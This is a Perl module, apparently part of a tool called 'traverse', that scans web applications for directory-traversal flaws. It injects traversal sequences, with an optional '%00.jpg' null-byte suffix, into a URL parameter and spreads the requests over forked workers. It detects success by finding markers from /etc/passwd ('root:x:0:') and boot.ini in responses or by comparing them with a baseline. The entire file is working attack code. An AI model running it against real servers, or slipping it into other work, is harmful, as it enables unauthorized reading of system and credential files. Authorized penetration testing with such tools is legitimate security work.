package Traverse::Attack;
use strict;
use warnings;

use Exporter qw(import);
use IO::Socket::INET;
use JSON::PP;
use POSIX qw(_exit ceil);
use Traverse::Sequences qw(corpus);

our @EXPORT_OK = qw(run parse_url escape_value request_path);

my $baseline_value = 'zztravbaseline';

sub run {
    my (%opt) = @_;
    my $url = $opt{url};
    $url = defined $url ? $url : '';
    $url =~ s/^\s+|\s+$//g;
    die "target url is required\n" unless length $url;
    die "only plain http targets are supported\n" unless $url =~ /^http:\/\//i;
    my $param       = $opt{param}       // 'file';
    my $depth       = $opt{depth}       // 6;
    my $markers     = $opt{markers} && @{ $opt{markers} } ? [@{ $opt{markers} }] : ['root:x:0:', '[boot loader]'];
    my $concurrency = $opt{concurrency} // 8;
    my $timeout     = $opt{timeout}     // 10;
    my $suffix      = $opt{suffix}      ? 1 : 0;

    my ($host, $port, $path, $query) = parse_url($url);
    die "target host is required\n" unless defined $host && length $host;
    my $base = $path . (defined $query ? $query : '');

    my @entries   = corpus($depth);
    my @sequences = map { $_->{sequence} } @entries;
    if ($suffix) {
        @sequences = map { /%00/ ? $_ : $_ . '%00.jpg' } @sequences;
    }

    my ($base_status, $base_length, $base_error) =
        fetch($host, $port, request_path($base, $param, $baseline_value), $timeout);
    my $requests = 1;
    my $errors   = $base_error ? 1 : 0;

    my @items = map {
        { index => $_, family => $entries[$_]{family}, sequence => $sequences[$_] }
    } 0 .. $#sequences;

    my @hits;
    if ($concurrency <= 1) {
        for my $item (@items) {
            my ($hit, $spent, $failed) =
                attempt($item, $host, $port, $base, $param, $markers, $timeout, $base_status, $base_length, $base_error);
            $requests += $spent;
            $errors   += $failed;
            push @hits, $hit if $hit;
        }
    }
    else {
        my $merged = fan_out(\@items, $concurrency, $host, $port, $base, $param, $markers, $timeout,
            $base_status, $base_length, $base_error);
        $requests += $merged->{requests};
        $errors   += $merged->{errors};
        @hits     = @{ $merged->{hits} };
    }

    @hits  = sort { $a->{index} <=> $b->{index} } @hits;
    my $winner = @hits ? $hits[0] : undef;
    return {
        url         => $url,
        param       => $param,
        depth       => $depth,
        suffix      => $suffix,
        concurrency => $concurrency,
        timeout     => $timeout,
        requests    => $requests,
        errors      => $errors,
        hits        => \@hits,
        winner      => $winner,
    };
}

sub attempt {
    my ($item, $host, $port, $base, $param, $markers, $timeout, $base_status, $base_length, $base_error) = @_;
    my $target = request_path($base, $param, escape_value($item->{sequence}));
    my ($status, $length, $error, $body) = fetch($host, $port, $target, $timeout);
    return (undef, 1, 1) if $error;
    my $hit;
    for my $marker (@$markers) {
        if (index($body, $marker) >= 0) {
            $hit = {
                %$item,
                reason => 'marker',
                marker => $marker,
                status => $status,
                length => $length,
            };
            last;
        }
    }
    if (!$hit && defined $base_status && !$base_error) {
        if ($status ne $base_status || $length != $base_length) {
            $hit = {
                %$item,
                reason => 'differential',
                marker => undef,
                status => $status,
                length => $length,
            };
        }
    }
    return ($hit, 1, 0);
}

sub fan_out {
    my ($items, $concurrency, $host, $port, $base, $param, $markers, $timeout,
        $base_status, $base_length, $base_error) = @_;

    my @queue = @$items;
    my $total = scalar @queue;
    $concurrency = $total if $concurrency > $total;
    my $per = ceil($total / $concurrency);
    my @chunks;
    while (@queue) {
        push @chunks, [splice(@queue, 0, $per)];
    }

    my @pipes;
    my @open_readers;
    for my $chunk (@chunks) {
        pipe(my $reader, my $writer) or die "pipe: $!";
        select((select($writer), $| = 1)[0]);
        my $pid = fork;
        die "fork: $!" unless defined $pid;
        if ($pid == 0) {
            close $reader;
            close $_ for @open_readers;
            my $result = { hits => [], requests => 0, errors => 0 };
            for my $item (@$chunk) {
                my ($hit, $spent, $failed) =
                    attempt($item, $host, $port, $base, $param, $markers, $timeout,
                        $base_status, $base_length, $base_error);
                $result->{requests} += $spent;
                $result->{errors}   += $failed;
                push @{ $result->{hits} }, $hit if $hit;
            }
            print {$writer} JSON::PP->new->canonical->encode($result);
            close $writer;
            _exit(0);
        }
        close $writer;
        push @open_readers, $reader;
        push @pipes, { pid => $pid, reader => $reader };
    }

    my $merged = { hits => [], requests => 0, errors => 0 };
    for my $pipe (@pipes) {
        my $fh   = $pipe->{reader};
        my $json = do { local $/; <$fh> };
        close $fh;
        waitpid $pipe->{pid}, 0;
        next unless defined $json && length $json;
        my $part = eval { JSON::PP->new->decode($json) };
        next unless $part;
        $merged->{requests} += $part->{requests} // 0;
        $merged->{errors}   += $part->{errors}   // 0;
        push @{ $merged->{hits} }, @{ $part->{hits} // [] };
    }
    return $merged;
}

sub parse_url {
    my ($url) = @_;
    my ($host, $port, $path, $query) =
        $url =~ m{^http://([^/:?]+)(?::(\d+))?([^?]*)?(\?.*)?$}i;
    return ($host, $port // 80, $path =~ /\S/ ? $path : '/', $query);
}

sub request_path {
    my ($path, $param, $value) = @_;
    my $joiner = $path =~ /\?/ ? '&' : '?';
    return $path . $joiner . $param . '=' . $value;
}

sub escape_value {
    my ($value) = @_;
    $value =~ s/ /%20/g;
    $value =~ s/&/%26/g;
    $value =~ s/#/%23/g;
    $value =~ s/\+/%2b/g;
    return $value;
}

sub fetch {
    my ($host, $port, $target, $timeout) = @_;
    my $socket = IO::Socket::INET->new(
        PeerAddr => $host,
        PeerPort => $port,
        Proto    => 'tcp',
        Timeout  => $timeout,
    );
    return (undef, undef, 1, undef) unless $socket;
    $socket->timeout($timeout);
    print {$socket} "GET $target HTTP/1.0\r\nHost: $host\r\nUser-Agent: traverse/$Traverse::VERSION\r\n"
        . "Connection: close\r\n\r\n";
    my $raw = '';
    while (my $chunk = <$socket>) {
        $raw .= $chunk;
    }
    close $socket;
    my ($head, $body) = $raw =~ /\A(.*?)\r?\n\r?\n(.*)\z/s ? ($1, $2) : ($raw, '');
    my $status_line = (split /\r?\n/, $head)[0] // '';
    my ($status) = $status_line =~ /^HTTP\/[\d.]+\s+(\d+)/;
    return ($status // '', length $body, 0, $body);
}

1;
